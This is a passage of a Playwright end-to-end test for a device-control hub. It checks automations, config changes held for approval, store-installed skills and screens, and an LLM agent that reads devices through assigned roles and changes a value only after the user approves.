        check("paused, a rule that is run says it did not and why", (await state("sim-console")).get(LEVEL) == before + 2)
        if shots: await owner.screenshot(path=f"{shots}/9e-automations-paused.png", full_page=True)
        await owner.click("#autoPause"); await owner.locator("#autoStatus", has_text="1 enabled").wait_for(timeout=8000)
        await owner.locator("#autoRules button", has_text="Disable").click()
        await owner.locator("#autoRules .chip", has_text="Disabled").wait_for(timeout=8000)
        # What a Save step stored is listed, with the rule that stored it, and can be removed once no rule uses it.
        check("with nothing saved there is no Saved values card", await owner.locator("#secSaved").is_hidden())
        keep = {"kind": "automation", "name": "Keep level", "do": [{"save": [{"device": "sim-console", "key": LEVEL}], "as": "before-talk"}]}
        await owner.evaluate("(rule) => fetch('/admin/api/automation/save', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify({id:'keep-level', rule})}).then(r => r.json())", keep)
        await owner.goto(base + "/admin/automations"); await owner.wait_for_selector("#autoProposed .item")
        await owner.locator("#autoProposed button", has_text="Approve").click(); await confirm()
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        kept = owner.locator("#autoRules .item", has_text="Keep level")
        await kept.wait_for(timeout=8000)
        await kept.locator("button", has_text="Enable").click(); await act()
        await kept.locator(".chip", has_text="Enabled").wait_for(timeout=8000)
        await kept.locator("button", has_text="Run now").click()
        await owner.locator("#secSaved:not([hidden]) .item").wait_for(timeout=8000)
        told = await owner.locator("#autoSaved").inner_text()
        check("saved values are listed by name, with how many, by which rule, and what uses them", all(w in told for w in ["before-talk", "1 value", "By Keep level", "Used by: Keep level"]) and "Saved " in told, told)
        check("saved values a rule still uses cannot be removed", await owner.locator("#autoSaved button").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/9f-saved-values.png", full_page=True)
        await kept.locator("button", has_text="Remove").click()
        await owner.locator("#autoSaved button", has_text="Remove").wait_for(timeout=8000)
        check("with the rule gone they are still listed, by the rule's id", "By keep-level" in await owner.locator("#autoSaved").inner_text())
        await owner.locator("#autoSaved button", has_text="Remove").click()
        await owner.locator("#secSaved").wait_for(state="hidden", timeout=8000)
        check("removed, the card is gone", await owner.locator("#autoSaved .item").count() == 0)
        await place("Settings"); await owner.wait_for_selector("#secConfig:not([hidden]) #configTrust")
        canvas_dir = os.path.join(re.search(r"in (.+)/devices\.", await owner.locator("#configWhere").inner_text()).group(1), "screens", "canvas")

        # --- Full screen, for any screen, from the bar ---
        await owner.goto(base + "/s/canvas")
        cv = owner.frame_locator("#screen")
        await cv.locator("#board").wait_for(timeout=10000)
        await owner.set_viewport_size({"width": 1440, "height": 900})
        await owner.wait_for_timeout(400)
        if await owner.evaluate("document.fullscreenEnabled || !!document.webkitFullscreenEnabled"):
            await owner.locator("#full").click()
            await owner.locator("#bar").wait_for(state="hidden", timeout=5000)
            await owner.wait_for_timeout(400)
            canvas_frame = next(f for f in owner.frames if "/screens/canvas/" in f.url)
            filled = await canvas_frame.evaluate("() => { const b = document.querySelector('#board').getBoundingClientRect(); return [Math.round(b.width), Math.round(b.bottom), innerWidth, innerHeight]; }")
            check("full screen hides the bar, offers the way out, and the canvas still fills the screen", await owner.locator("#bar").is_hidden() and await owner.locator("#unfull").is_visible() and filled[0] > filled[2] - 60 and filled[1] <= filled[3], str(filled))
            if shots: await owner.screenshot(path=f"{shots}/13c-canvas-full-screen.png")
            check("in full screen a canvas is controls only: no name, no Edit, no list of canvases", await cv.locator("#arrange").is_hidden() and await cv.locator("h1").is_hidden() and await cv.locator("#switcher").is_hidden())
            await owner.mouse.move(700, 4)
            await owner.locator("#unfull").click()
            await owner.locator("#bar").wait_for(timeout=5000)
            await cv.locator("#arrange").wait_for()
            check("Exit full screen brings the bar back, and the canvas's own buttons", await owner.locator("#bar").is_visible() and await owner.locator("#unfull").is_hidden())
        await owner.set_viewport_size({"width": 390, "height": 844})

        # Sam was turned off earlier. The owner turns Sam back on, and Sam signs in again.
        await admin("/admin/api/person/disabled", {"id": sam_id, "disabled": False})
        await pg.goto(base + "/signin"); await pg.fill("#name", "Sam"); await pg.fill("#secret", SAM_PIN); await pg.click("#go")
        await pg.wait_for_url("**/s/one-fader")
        await pg.locator("#barWho", has_text="S").wait_for(timeout=8000)
        check("turned back on, Sam signs in again and is home", "/s/one-fader" in pg.url and await pg.inner_text("#barWho") == "S")

        # --- Someone who can only write files proposes a change. The hub does what is safe, and asks about the rest ---
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#secConfig:not([hidden]) #configTrust")
        folder = re.search(r"in (.+)/devices\.", await owner.locator("#configWhere").inner_text()).group(1)
        check("a hub starts out strict about what files may do", "Strict:" in await owner.locator("#configTrust").inner_text())
        path = os.path.join(folder, "devices", "sim-switch.json")
        with open(path) as f: device = json.load(f)
        check("the file says what the hub holds, and no more", device["control"] is True and device["name"] == "Simulated switch", str(device))
        device["control"] = False
        device["reach"]["allowed"] = device["reach"]["allowed"] + ["10.0.0.7:9000"]
        with open(path, "w") as f: json.dump(device, f)
        await owner.goto(base + "/admin")
        await owner.locator("#needs .need", has_text="2 config changes pending, 1 requiring approval.").wait_for(timeout=20000)
        check("Home says the files propose something, and how much of it needs a yes", True)
        await owner.locator("#needs .need", has_text="config changes").locator("a.open").click()
        await owner.wait_for_selector("#configList .change")
        told = await owner.locator("#configList").inner_text()
        check("the Hub place says each change in words, and which one waits", "Disable control of Simulated switch" in told and "Allow Simulated switch to connect to 10.0.0.7:9000 (local network)" in told and told.count("Requires approval") == 1 and told.count("Ready to apply") == 1, told)
        if shots: await owner.screenshot(path=f"{shots}/9-config-proposed.png", full_page=True)
        await owner.click("#configApply")
        asked = await owner.locator("#dlgBody").inner_text()
        check("applying shows what will be done, and it is only the change that hands out nothing", "Disable control of Simulated switch" in asked and "10.0.0.7" not in asked, asked)
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => document.querySelectorAll('#configList .change').length === 1")
        drivers = (await (await owner_ctx.request.get(base + "/admin/api/all")).json())["drivers"]
        switch = next(d for d in drivers if d["id"] == "sim-switch")
        check("what was safe is done, and what hands out power is not", switch["mode"] == "listen" and not any("10.0.0.7" in g["words"] for g in switch["grants"]), str(switch["grants"]))
        await owner.locator("#configList .change").get_by_role("button", name="Approve").click()
        check("saying yes shows exactly what is being said yes to", "connect to 10.0.0.7:9000 (local network)" in await owner.locator("#dlgBody").inner_text())
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#configList .status.ok", has_text="In sync. No pending changes.").wait_for(timeout=15000)
        drivers = (await (await owner_ctx.request.get(base + "/admin/api/all")).json())["drivers"]
        switch = next(d for d in drivers if d["id"] == "sim-switch")
        check("after the yes, the device holds it", any("10.0.0.7" in g["words"] for g in switch["grants"]), str(switch["grants"]))
        await owner.locator("#configTrust").get_by_role("button", name="Change").click()
        await owner.locator("#dlgBody label.check", has_text="Trusted for 1 hour").locator("input").check()
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#configTrust", has_text="Returns to strict in 60 minutes").wait_for(timeout=10000)
        check("trusting can be turned on for an hour, and the page says when it ends", "Trusted for 1 hour" in await owner.locator("#configTrust").inner_text())
        if shots: await owner.screenshot(path=f"{shots}/9b-config-trusting.png", full_page=True)

        # --- Skills: written ways of doing a job, which the agent is offered ---
        async def ok_dialog():
            await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#secSkills .skill")
        came = owner.locator("#secSkills .skill[data-skill='explain-a-change']")
        told = await came.inner_text()
        check("Settings lists the skill that comes with the hub, what it is for and what it needs", "Explain a change" in told and "Use when someone asks why" in told and "Came with Skillfully" in told and "Requires: the log" in told, told)
        check("and one that came with the hub is the store's like any other: it can be removed", await came.locator("button", has_text="Remove").count() == 1)
        await owner.click("#skillAdd"); await owner.wait_for_selector("#skillShelf .skill[data-skill='before-a-service']")
        check("Add skill lists what the store has, and nothing is chosen yet", "Before a service" in await owner.locator("#skillShelf").inner_text() and await owner.locator("#dlgOk").is_disabled())
        await owner.click("#skillShelf .skill[data-skill='before-a-service'] button"); await owner.wait_for_selector("#skillRest:not([hidden]) details.skill-text")
        shown = await owner.locator("#skillRest").inner_text()
        check("choosing one shows what it is for, what it needs, and that it adds no access", "Use when asked whether everything is ready" in shown and "Requires: any device." in shown and "It adds no access" in shown and "Built by the store" in shown, shown)
        await owner.click("#skillRest details.skill-text summary")
        words = owner.locator("#skillRest details.skill-text pre")
        check("and every word of it can be read first, as text", "Never change a value." in await words.inner_text() and await words.locator("*").count() == 0)
        await ok_dialog()
        added = owner.locator("#secSkills .skill[data-skill='before-a-service']")
        await added.wait_for()
        told = await added.inner_text()
        check("added, it is listed as from the store, with a Remove", "Version 1.0.0" in told and "From the store" in told and await added.locator("button", has_text="Remove").count() == 1, told)
        check("and the page says it was added", "Added Before a service." in await owner.locator("#skillsMsg").inner_text())
        await owner.click("#skillAdd"); await owner.wait_for_selector("#skillShelf .skill[data-skill='before-a-service']")
        again = owner.locator("#skillShelf .skill[data-skill='before-a-service'] button")
        check("the store's list then says it is installed", await again.inner_text() == "Installed" and await again.is_disabled())
        await owner.keyboard.press("Escape"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        # The store publishes a newer one. Home says so without the Hub place being opened, and leads there.
        urllib.request.build_opener(urllib.request.ProxyHandler({})).open(f"http://127.0.0.1:{os.environ.get('STORE_PORT', '7008')}/publish-newer-skill").read()
        newer_skill = owner.locator("#needsList > *", has_text="Update available for the skill Before a service: version 1.1.0.")
        for _ in range(40):
            await owner.goto(base + "/admin"); await owner.wait_for_selector("#homeStatus")
            await owner.wait_for_timeout(300)
            if await newer_skill.count(): break
            await owner.wait_for_timeout(300)
        check("Home says a skill has a newer version in the store", await newer_skill.count() == 1, await owner.locator("#needsList").inner_text())
        await newer_skill.locator("a", has_text="Open Hub").click(); await owner.wait_for_selector("#secSkills .skill[data-skill='before-a-service']")
        added = owner.locator("#secSkills .skill[data-skill='before-a-service']")
        check("and leads to where skills are kept, where the skill offers it", owner.url.endswith("/admin/hub") and await added.locator("button", has_text="Update to 1.1.0").count() == 1, await added.inner_text())
        await added.locator("button", has_text="Remove").click(); await ok_dialog()
        await owner.wait_for_function("() => !document.querySelector(\"#secSkills .skill[data-skill='before-a-service']\")")
        check("removed, it is gone and the one that came with the hub is still there", await owner.locator("#secSkills .skill").count() == 1)
        said = await (await owner_ctx.request.get(base + "/admin/api/log?kind=devices")).json()
        titles = [x["title"] + ": " + x.get("about", "") for x in said["lines"] if x["title"].startswith("Skill ")]
        check("and both are in the log as what they were", titles[:2] == ["Skill removed: Before a service", "Skill added: Before a service"], str(titles))

        # --- Screens from the store: added, opened, replaced by a newer one, and removed ---
        await owner.goto(base + "/admin/screens"); await owner.wait_for_selector("#screens .item")
        built_in = owner.locator("#screens .item[data-screen='controls']")
        told = await built_in.inner_text()
        check("Screens says which version each screen is and that it came with the hub, and one that did can be removed like any other", "Version " in told and "Came with Skillfully" in told and await built_in.locator("button", has_text="Remove").count() == 1, told)
        await owner.click("#screenAdd"); await owner.wait_for_selector("#screenShelf .item[data-screen='stage-list']")
        check("Add screen lists what the store has, and nothing is chosen yet", "Stage list" in await owner.locator("#screenShelf").inner_text() and await owner.locator("#dlgOk").is_disabled())
        await owner.click("#screenShelf .item[data-screen='stage-list'] button"); await owner.wait_for_selector("#screenRest:not([hidden]) h4")
        seen = await owner.locator("#screenRest").inner_text()
        check("choosing one shows what it can use and where it is from, and says it gets only what is chosen here", "Any device: read only" in seen and "See the list" in seen and "It gets only what you choose here" in seen and "Built by the store" in seen, seen)
        offered = [await l.inner_text() for l in await owner.locator("#setupDevices label.check").all()]
        roles_offered = await owner.locator("#setupRoles").inner_text()
        check("and the same page is where its devices and the roles that may use it are chosen, with the role it suggests", "Simulated board" in offered and "Musician" in roles_offered and "Make the role “Stage hand”, with: See the list" in roles_offered and await owner.locator("#screenRest input:checked").count() == 0, str(offered) + roles_offered)
        await owner.locator("#setupDevices label.check", has_text="Simulated board").locator("input").check()
        await owner.locator("#setupRoles .offer label.check", has_text="Musician").locator("input").check()
        if shots: await owner.screenshot(path=f"{shots}/15b-screen-from-store.png", full_page=True)
        await ok_dialog()
        listed = owner.locator("#screens .item[data-screen='stage-list']")
        await listed.wait_for()
        told = await listed.inner_text()
        check("added, it is listed as from the store, with a Remove and the device chosen for it", "Version 1.0.0" in told and "From the store" in told and await listed.locator("button", has_text="Remove").count() == 1 and "Simulated board" in told, told)
        check("and the page says back what was chosen", "Added Stage list, with 1 device for Musician." in await owner.locator("#screensMsg").inner_text(), await owner.locator("#screensMsg").inner_text())
        granted = await owner.evaluate("async () => (await (await fetch('/admin/api/all')).json()).roles.find((r) => r.name === 'Musician').grants['stage-list']")
        check("the role was given what was ticked, and nothing else changed for it", granted == ["see"], str(granted))
        # Someone has it open while a newer one takes its place.
        watcher = await owner_ctx.new_page()
        await watcher.goto(base + "/s/stage-list")
        stage = watcher.frame_locator("#screen")
        await stage.locator("#devices li", has_text="Simulated board").wait_for(timeout=8000)
        check("it opens like any screen, shut in its frame, and is told of the device it was given", await stage.locator("#v").inner_text() == "Stage list 1.0.0" and await watcher.locator("#screen").get_attribute("sandbox") is not None)
        urllib.request.build_opener(urllib.request.ProxyHandler({})).open(f"http://127.0.0.1:{os.environ.get('STORE_PORT', '7008')}/publish-newer-screen").read()
        up = owner.locator("#screens .item[data-screen='stage-list'] button", has_text="Update to 1.1.0")
        for _ in range(40):
            await owner.reload(); await owner.wait_for_selector("#screens .item[data-screen='stage-list']")
            if await up.count(): break
            await owner.wait_for_timeout(500)
        check("when the store has a newer one, the screen offers the update", await up.count() == 1)
        # Nobody has to open Screens to find that out. Home says so, and leads there.
        await owner.goto(base + "/admin"); await owner.wait_for_selector("#needs:not([hidden]) #needsList")
        waiting = owner.locator("#needsList > *", has_text="Update available for Stage list: version 1.1.0.")
        check("Home says a screen has a newer version in the store, among what needs attention", await waiting.count() == 1, await owner.locator("#needsList").inner_text())
        await waiting.locator("a", has_text="Open Screens").click(); await owner.wait_for_selector("#screens .item[data-screen='stage-list']")
        check("and leads to Screens, where it is looked at before it is taken", await places_shown() == ["screens"] and await up.count() == 1, owner.url)
        await up.click(); await owner.wait_for_selector("#screenRest h4")
        seen = await owner.locator("#screenRest").inner_text()
        check("before it is replaced, what the newer one could do that this one cannot is set out", "What changes: it can do more" in seen and "Can now use: Any device: read and change" in seen and "“See the list” would allow more" in seen and "replaces 1.0.0" in seen, seen)
        if shots: await owner.screenshot(path=f"{shots}/15c-screen-update.png")
        await ok_dialog()
        await owner.wait_for_function("() => document.querySelector(\"#screens .item[data-screen='stage-list']\")?.textContent.includes('Version 1.1.0')")
        await stage.locator("#v", has_text="1.1.0").wait_for(timeout=15000)
        check("replaced, it keeps its device, and the page that had it open shows the new one by itself", await stage.locator("#devices li", has_text="Simulated board").count() == 1 and "Updated Stage list to 1.1.0." in await owner.locator("#screensMsg").inner_text())
        await owner.goto(base + "/admin"); await owner.wait_for_selector("#homeStatus")
        await owner.wait_for_timeout(300)
        check("once it is taken, Home no longer says so", "Stage list" not in await owner.locator("#needsList").inner_text(), await owner.locator("#needsList").inner_text())
        await owner.goto(base + "/admin/screens"); await owner.wait_for_selector("#screens .item[data-screen='stage-list']")
        await owner.locator("#screens .item[data-screen='stage-list'] button", has_text="Remove").click(); await ok_dialog()
        await owner.wait_for_function("() => !document.querySelector(\"#screens .item[data-screen='stage-list']\")")
        await watcher.wait_for_url(lambda u: "/s/stage-list" not in u, timeout=15000)
        check("removed, it is gone from the list, and the page that had it open is sent somewhere else", "/s/stage-list" not in watcher.url and await owner.locator("#screens .item[data-screen='controls']").count() == 1)
        left = await owner.evaluate("async () => 'stage-list' in (await (await fetch('/admin/api/all')).json()).roles.find((r) => r.name === 'Musician').grants")
        check("and the role no longer allows anything on it", left is False, str(left))
        await watcher.close()
        said = await (await owner_ctx.request.get(base + "/admin/api/log?kind=devices")).json()
        titles = [x["title"] + ": " + x.get("about", "") for x in said["lines"] if x["title"].startswith("Screen ")]
        check("and all three are in the log as what they were", titles[:3] == ["Screen removed: Stage list", "Screen updated: Stage list", "Screen added: Stage list"], str(titles))

        # --- The agent: someone on the team who is not a person ---
        secret_key = "sk-browser-test-key-123456"
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#agentMake")
        check("the Hub place says what an agent is before there is one", "team member backed by a language model" in await owner.locator("#secAgent").inner_text())
        await owner.click("#agentMake"); await owner.fill("#agentName", "Robin"); await ok_dialog()
        await owner.wait_for_selector("#agentStatus")
        told = await owner.locator("#secAgent").inner_text()
        check("made, it is off with no roles and no key, says so, and cannot be turned on yet", "Disabled" in told and "No roles. It has no access" in told and "Not set. Get an API key" in told and await owner.locator("#agentTurn").is_disabled(), told)
        await owner.click("#agentKeySet"); await owner.fill("#agentKey", secret_key); await ok_dialog()
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('Hidden.')")
        everything = await (await owner_ctx.request.get(base + "/admin/api/all")).text()
        check("its key is kept and never shown again: not on the page, and not in what the page is told", secret_key not in await owner.content() and secret_key not in everything and '"keySet":true' in everything)
        await owner.click("#agentTurn"); await ok_dialog()
        await owner.locator("#agentStatus", has_text="Enabled").wait_for(timeout=8000)
        check("with a key it can be turned on, after a yes", True)
        if shots: await owner.screenshot(path=f"{shots}/12-agent.png", full_page=True)
        await place("People"); await owner.wait_for_selector("#people .item")
        robin = owner.locator("#people .item", has=owner.locator("h3", has_text="Robin"))
        await more(robin)
        check("under People it is one of the team, marked as the agent, with roles to give and no way to sign in", "Agent" in await robin.inner_text() and await robin.get_by_role("button", name="Roles").count() == 1 and await robin.get_by_role("button", name="Invite").count() == 0 and await robin.get_by_role("button", name="Reset sign-in").count() == 0, await robin.inner_text())

        # --- Asking it something. It thinks with a pretend model on this computer. ---
        model = f"http://127.0.0.1:{os.environ.get('MODEL_PORT', '7009')}"
        heard = lambda: json.loads(urllib.request.build_opener(urllib.request.ProxyHandler({})).open(model + "/heard").read())
        await place("Settings"); await owner.wait_for_selector("#agentStatus")
        told = await owner.locator("#secAgent").inner_text()
        check("on, it can be asked something, and the card says it can see no devices yet and how to change that", await owner.locator("#agentAsk").is_visible() and "No devices. Assign a role" in told, told)
        await owner.click("#agentModelSet"); await owner.fill("#agentAddress", model); await ok_dialog()
        await owner.wait_for_function("(m) => document.querySelector('#secAgent').innerText.includes(m.replace('http://', ''))", arg=model)
        await owner.fill("#agentQuestion", "Is anything not working?"); await owner.click("#agentAskGo")
        await owner.locator("#agentSaid.said").wait_for(timeout=15000)
        check("with no roles it looks, sees nothing, and says so", await owner.locator("#agentSaid").inner_text() == "I cannot see any devices yet." and "Listed devices: none accessible" in await owner.locator("#agentLooked").inner_text(), await owner.locator("#agentAnswer").inner_text())
        # Given a musician's role, it sees what a musician with no mix of their own sees: the names on the board.
        await place("People"); await owner.wait_for_selector("#people .item")
        await robin.get_by_role("button", name="Roles").click()
        await owner.locator("#dlgBody label.check", has_text="Musician").locator("input").check()
        await ok_dialog()
        await place("Settings"); await owner.locator("#secAgent", has_text="Access").wait_for()
        await owner.wait_for_function("() => /Access\\s+Simulated board\\./.test(document.querySelector('#secAgent').innerText)")
        check("given a role, the card names the devices it can now see", True)
        await owner.fill("#agentQuestion", "Is anything not working?"); await owner.press("#agentQuestion", "Enter")
        await owner.locator("#agentSaid.said", has_text="Simulated board").wait_for(timeout=15000)
        answer = await owner.locator("#agentAnswer").inner_text()
        check("asked again, it answers from what it can see, and the page says what it looked at and what that cost", "I can see Simulated board (48 values). Nothing looks wrong." in answer and "Listed devices: Simulated board" in answer and "2 model requests, 1,880 tokens" in answer, answer)
        await owner.fill("#agentQuestion", "And now?")
        await owner.wait_for_timeout(4600)
        check("the answer and a question being typed stay put while the page keeps itself current", "Nothing looks wrong." in await owner.locator("#agentSaid").inner_text() and await owner.input_value("#agentQuestion") == "And now?")
        h = heard()
        check("its model heard the key in the one place it belongs, and no person's name at all", h["asked"] == 4 and set(h["keys"]) == {secret_key} and secret_key not in h["text"] and "Sam" not in h["text"] and "Evan" not in h["text"], str(h["keys"]))
        if shots: await owner.screenshot(path=f"{shots}/13-agent-asked.png", full_page=True)

        # --- Which version this is ---
        await place("Settings"); await owner.wait_for_selector("#version .item")
        check("the Hub place says which version is running, and a hub run from its source says it is not updated by a button", "Running from source" in await owner.locator("#secVersion").inner_text() and await owner.locator("#versionGo").count() == 0)

        # --- Choosing its model from what its key can use ---
        await place("Settings"); await owner.wait_for_selector("#agentModelSet")
        await owner.click("#agentModelSet")
        await owner.locator("#agentModel option", has_text="Pretend Large 2 (pretend-large-2)").wait_for(state="attached", timeout=8000)
        options = await owner.locator("#agentModel option").all_inner_texts()
        check("the model is chosen from a list the hub asked the model's service for, with the one in use kept in it", options == ["claude-sonnet-5-5 (current)", "Pretend Large 2 (pretend-large-2)", "Pretend Small 2 (pretend-small-2)", "Other…"] and await owner.locator("#agentModelOther").is_hidden(), str(options))
        check("choosing a model asks for no PIN, and changing where the key is sent does", await owner.locator("#confirm").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/13b-agent-model.png")
        await owner.select_option("#agentModel", "pretend-small-2")
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('pretend-small-2 · ')")
        check("the chosen model is the agent's model", True)
        await owner.click("#agentModelSet")
        await owner.locator("#agentModel option", has_text="Pretend Large 2").wait_for(state="attached", timeout=8000)
        await owner.select_option("#agentModel", label="Other…")
        await owner.fill("#agentModelOther", "claude-sonnet-5-5")
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('claude-sonnet-5-5 · ')")
        check("a model that is not in the list can still be typed", True)
        # Which API the agent's provider speaks is chosen in the same place as its model and endpoint.
        await owner.click("#agentModelSet"); await owner.wait_for_selector("#agentSpeaks")
        check("an agent is asked through the Messages API until told otherwise", await owner.input_value("#agentSpeaks") == "messages")
        await owner.select_option("#agentSpeaks", "chat")
        # The list of models may still be on its way. When it lands it must not take this note away.
        await owner.wait_for_timeout(1500)
        check("choosing the other API says its models can be chosen once that is saved", "that provider's models" in await owner.locator("#agentModelNote").inner_text())
        await owner.locator("#dlgForm button[value='cancel']").click(); await owner.wait_for_selector("#dlg:not([open])", state="attached")

        # How far one question may go is on the card, and is changed there.
        check("the agent's card shows its max steps and max output tokens", "Max steps: 12 · Max output tokens: 8,192 · Time limit: 5 min" in await owner.locator("#secAgent").inner_text())
        await owner.click("#agentLimitsSet"); await owner.fill("#agentSteps", "20"); await owner.fill("#agentTokens", "16000"); await owner.fill("#agentSeconds", "600"); await ok_dialog()
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('Max steps: 20 · Max output tokens: 16,000 · Time limit: 10 min')")
        check("the limits are changed from the card, and it says the new ones", True)
        if shots: await owner.locator("#secAgent").screenshot(path=os.path.join(shots, "13b-agent-limits.png"))

        # A second agent, for someone with a key of their own. The first stays the default.
        check("one agent answers everyone who may ask", "Everyone who may ask." in await owner.locator("#secAgent").inner_text())
        await owner.click("#agentAdd"); await owner.fill("#agentName", "Kit"); await ok_dialog()
        await owner.wait_for_selector("#agentWhich")
        options = await owner.locator("#agentWhich option").all_text_contents()
        check("the card chooses between the agents, and says which is the default", options == ["Robin (default)", "Kit"], str(options))
        told = await owner.locator("#agent").inner_text()
        check("a new agent is shown once made: the default's roles, no key, off, and nobody's until it is given", "Nobody yet" in told and "Not set" in told and "Disabled" in told and "No roles" not in told, told[:400])
        if shots: await owner.locator("#secAgent").screenshot(path=os.path.join(shots, "13c-agents.png"))
        await place("People")
        sam_row = owner.locator("#people .item", has_text="Sam")
        await more(sam_row); await sam_row.get_by_role("button", name="Agent", exact=True).click()
        await owner.select_option("#personAgent", label="Kit"); await ok_dialog()
        await owner.locator("#people .item", has_text="Agent: Kit").wait_for(timeout=8000)
        check("a person is given the other agent under People, and their row says so", "Sam" in await owner.locator("#people .item", has_text="Agent: Kit").inner_text())
        await more(sam_row); await sam_row.get_by_role("button", name="Agent", exact=True).click()
        await owner.select_option("#personAgent", label="Robin (default)"); await ok_dialog()
        await owner.locator("#people .item", has_text="Agent: Kit").wait_for(state="detached", timeout=8000)
        check("given the default again, nothing is said: the default is what everyone has", True)
        await place("Settings"); await owner.select_option("#agentWhich", label="Robin (default)")

        # --- Talking to it, on a screen of its own ---
        await owner.goto(base + "/s/ask")
        ask = owner.frame_locator("#screen")
        await ask.locator("#name", has_text="Ask Robin").wait_for(timeout=8000)
        check("the Ask screen names the agent, says what it answers from, and offers a place to start", "Ready" in await ask.locator("#linkText").inner_text() and await ask.locator(".start button").count() == 2 and await ask.locator("#fresh").is_hidden())
        if shots: await owner.screenshot(path=f"{shots}/14-ask-empty.png")
        await ask.locator("#q").fill("Is anything not working?"); await ask.locator("#q").press("Enter")
        await ask.locator(".theirs", has_text="Nothing looks wrong.").wait_for(timeout=15000)
        await ask.locator("#send", has_text="Ask").wait_for()
        said = await ask.locator("#talk").inner_text()
        check("asked, the question, what it looked at and its answer are shown in order, and the box is cleared", said.index("Is anything not working?") < said.index("Listed devices: Simulated board") < said.index("I can see Simulated board (48 values). Nothing looks wrong.") and await ask.locator("#q").input_value() == "" and await ask.locator(".waiting").count() == 0, said)
        check("what the agent says is shown as words and never run", await ask.locator("#talk img, #talk script, #talk a").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/15-ask.png")
        await owner.reload()
        ask = owner.frame_locator("#screen")
        await ask.locator(".theirs", has_text="Nothing looks wrong.").wait_for(timeout=8000)
        check("come back to, the conversation is still there", await ask.locator(".mine").count() == 1 and await ask.locator("#fresh").is_visible())
        await ask.locator("#fresh").click()
        await ask.locator(".start").wait_for()
        check("Start over empties it", await ask.locator(".mine, .theirs").count() == 0)
        # --- Having it do something: it asks, in the hub's words, and only a yes does it ---
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        await robin.get_by_role("button", name="Assign").click()
        await owner.fill("#slot_ears", "1"); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        level = lambda: json.loads(urllib.request.build_opener(urllib.request.ProxyHandler({})).open(urllib.request.Request(base + "/api/state?plugin=sim-console", headers={"cookie": owner_cookie})).read())["console/input/1/bus/1/level"]
        owner_cookie = "; ".join(f"{c['name']}={c['value']}" for c in await owner_ctx.cookies())
        before = level()
        await owner.goto(base + "/s/ask")
        ask = owner.frame_locator("#screen")
        await ask.locator("#name", has_text="Ask Robin").wait_for(timeout=8000)
        await ask.locator("#q").fill("Set input 1 in bus 1 to -7.5"); await ask.locator("#send").click()
        await ask.locator(".yesno").wait_for(timeout=15000)
        card = await ask.locator(".yesno").inner_text()
        check("asked to change something, it stops and the hub asks yes or no, showing exactly what would change", "Set Send level (console/input/1/bus/1/level) on Simulated board to -7.5 dB?" in card and "Approve" in card and await ask.locator("#q").is_disabled() and level() == before, card)
        if shots: await owner.screenshot(path=f"{shots}/16-ask-yes-or-no.png")
        await ask.locator(".yesno button.no").click()
        await ask.locator(".theirs", has_text="Declined by the user").wait_for(timeout=15000)
        await ask.locator("#send", has_text="Ask").wait_for()
        check("No, and nothing is changed", level() == before and "Declined" in await ask.locator("#talk").inner_text())
        await ask.locator("#q").fill("Set input 1 in bus 1 to -7.5"); await ask.locator("#q").press("Enter")
        await ask.locator(".yesno").wait_for(timeout=15000)
        await ask.locator(".yesno button", has_text="Approve").click()
        await ask.locator(".theirs", has_text="it was done").wait_for(timeout=15000)
        await ask.locator("#send", has_text="Ask").wait_for()
        said = await ask.locator("#talk").inner_text()
        check("Yes, and it is done: the board holds it and the screen says so", before != -7.5 and level() == -7.5 and "Approved" in said and "Done: now -7.5" in said, f"{level()} {said}")
        if shots: await owner.screenshot(path=f"{shots}/17-ask-done.png")

        # --- Ask opens beside the screen you are on, from a word in the bar ---
        await owner.set_viewport_size({"width": 390, "height": 844})
        await owner.goto(base + "/s/one-fader")
        link = owner.locator("#besides a", has_text="Ask")
        await link.wait_for()
        await owner.click("#barHere")
        places = await owner.locator("#barList a").all_inner_texts()
        current = await owner.locator("#barList a[aria-current]").inner_text()
        await owner.click("#barHere")
        check("on a phone the screen you are on opens the list of screens; Ask is a word in the bar, not one of them; the admin pages are the gear", "Ask" not in places and current == "One fader" and await owner.locator("#barHere").inner_text() == "One fader" and await owner.locator("#barAdmin").is_visible() and await owner.locator("#beside").is_hidden(), str(places))
        await link.click()
        beside = owner.frame_locator("#besideFrame")
        await beside.locator("#name", has_text="Ask Robin").wait_for(timeout=8000)
        fader = owner.frame_locator("#screen")
        box_s = await owner.locator("#screen").bounding_box(); box_b = await owner.locator("#beside").bounding_box()
        check("opened, it is below the screen on a phone, and the screen is still whole and still there", await link.get_attribute("aria-expanded") == "true" and box_s["height"] > 150 and abs(box_s["y"] + box_s["height"] - box_b["y"]) < 2 and box_b["y"] + box_b["height"] <= 845 and await fader.locator("#fader").is_visible(), f"{box_s} {box_b}")
        await beside.locator("#q").fill("Is anything not working?"); await beside.locator("#q").press("Enter")
        await beside.locator(".theirs", has_text="Nothing looks wrong.").wait_for(timeout=15000)
        await beside.locator("#send", has_text="Ask").wait_for()
        if shots: await owner.screenshot(path=f"{shots}/18-ask-beside-phone.png")
        # The screen beside it is still live: its own connection, its own values.
        check("the screen it is beside still works while it is open", await fader.locator("#led.on").count() == 1)
        await owner.goto(base + "/s/canvas")
